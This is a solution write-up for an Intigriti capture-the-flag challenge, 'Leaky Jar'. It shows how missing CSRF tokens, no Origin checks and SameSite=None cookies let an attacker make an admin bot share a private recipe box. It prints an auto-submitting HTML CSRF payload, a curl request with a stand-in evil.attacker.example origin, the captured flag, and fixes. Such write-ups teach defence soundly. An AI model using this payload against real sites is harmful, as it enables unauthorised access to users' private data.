# Intigriti June Bonus Challenge — "Leaky Jar" — Solution

**Challenge:** https://leakyjar.intigriti.io/challenge
**Author:** ProxyNomadd
**Vulnerable component:** `https://leakyjar.intigriti.io/share`
**Type:** CWE-352 Cross-Site Request Forgery

## Flag
```
INTIGRITI{019ef404-1e44-7748-bdcf-ca7b12dbfee0}
```

---

## Summary

The recipe-box **share** endpoint (`POST /share`) is vulnerable to **CSRF**:

- It has **no anti-CSRF token** (the form contains only `username`, no per-session secret).
- It performs **no `Origin`/`Referer` validation** (a forged cross-site request is accepted).
- The session cookie is set `Secure; HttpOnly; **SameSite=None**`, so it is sent on cross-site POST requests.

`/share` shares the **currently-authenticated user's** recipe box with the supplied username.
An attacker hosts a page that auto-submits a cross-site `POST /share` with the attacker's username.
When the victim — the **"Master Baker" (`admin`)**, who owns the secret flag recipe — opens that page
(via the site's `/submit` "Report a recipe" feature), `admin`'s own session shares **admin's private box**
with the attacker. The attacker then reads the flag from their own "Shared with you" list.

This requires **no user interaction** (the form auto-fires on page load), is **not self-XSS**, and is **not MITM**.

---

## The vulnerability (evidence)

1. **Share endpoint shape** — the `/vault` page contains:
   ```html
   <form method="POST" action="/share">
     <input name="username">
   </form>
   ```
   `/share` shares the currently-authenticated user's box with the given `username`. POST-only (`GET` → 405).

2. **No CSRF token** — the form contains only `username`; no per-session random token to forge.

3. **No Origin/Referer check** — sending `POST /share` with `Origin: https://evil.example` still performs the share.

4. **Cross-site-sendable cookie** — login responds with:
   ```
   Set-Cookie: session=...; Secure; HttpOnly; Path=/; SameSite=None
   ```
   `SameSite=None` ⇒ the cookie is attached to a cross-site top-level POST navigation (works in latest Chrome).

5. **Access control is otherwise correct (no IDOR)** — `/vault/<uuid>` returns *"This recipe box hasn't been
   shared with you"* unless explicitly shared. The only way to read admin's box is to make admin share it —
   which CSRF achieves.

6. **Victim trigger** — `/submit` ("the Master Baker will take a look") makes the logged-in `admin` bot visit
   any attacker-supplied `https://` URL.

---

## Payload

HTML page hosted on any public HTTPS URL. It auto-submits a cross-site POST to `/share` with the attacker's
account — fires automatically on load (no user interaction):

```html
<!doctype html>
<html><body>
<form id="f" action="https://leakyjar.intigriti.io/share" method="POST">
  <input type="hidden" name="username" value="black0ut_poc">
</form>
<script>document.getElementById('f').submit();</script>
</body></html>
```

---

## Steps to solve

1. Register an attacker account on Leaky Jar (used here: `black0ut_poc`).
2. Host the payload above (`value="black0ut_poc"`) on any public HTTPS page.
3. Open `/submit` ("Report a recipe") and send that URL to the Master Baker.
4. The `admin` bot opens the page → its browser auto-submits `POST /share` with admin's `SameSite=None`
   session → **admin's private box is shared with `black0ut_poc`**.
5. Log in as `black0ut_poc` → `/vault` → **"Shared with you → admin's recipe box → View"**.
6. The flag is the *"Master Baker's Secret Recipe"*:
   `INTIGRITI{019ef404-1e44-7748-bdcf-ca7b12dbfee0}`

---

## Supporting proof — the CSRF mechanism, demonstrated without any hosting

Using two self-registered accounts (a *victim* and an *attacker*), a single forged **cross-site**
`POST /share` (with `Origin: https://evil.attacker.example` and the victim's `SameSite=None` cookie —
exactly what a browser auto-sends when the victim loads the trap page) leaks the victim's private data:

```
# attacker, before:  /vault "Shared with you" -> "No one has shared their recipe box with you yet"

# the forged cross-site request (what the victim's browser sends on loading the payload):
curl -b <victim-cookie> -X POST https://leakyjar.intigriti.io/share \
     -H "Origin: https://evil.attacker.example" \
     --data-urlencode "username=<attacker>"
# -> HTTP 302 (accepted, no token / no origin check)

# attacker, after:   /vault "Shared with you" -> victim's box -> reads victim's private "SECRET-DATA"
```

The real flag retrieval is identical, except the victim is `admin` — so admin's browser must attach
admin's cookie, which is why the public-hosted page is delivered to the `admin` bot via `/submit`.

---

## Impact

An attacker can read the private recipe box of any victim who opens an attacker-controlled page while
logged in — including the admin ("Master Baker"), whose box contains the secret flag recipe. This is a
one-request, zero-interaction (auto-submitting) cross-site attack that discloses confidential per-user
data and alters the victim's sharing state. It is not self-XSS and not MITM.

---

## Recommended solution

- Add a per-session, unpredictable anti-CSRF token to `/share` and all state-changing POST requests, and
  verify it server-side.
- Set the session cookie to `SameSite=Lax` (or `Strict`) instead of `SameSite=None`.
- Validate the `Origin`/`Referer` header on state-changing requests.

---

## CVSS 4.0

`CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N`
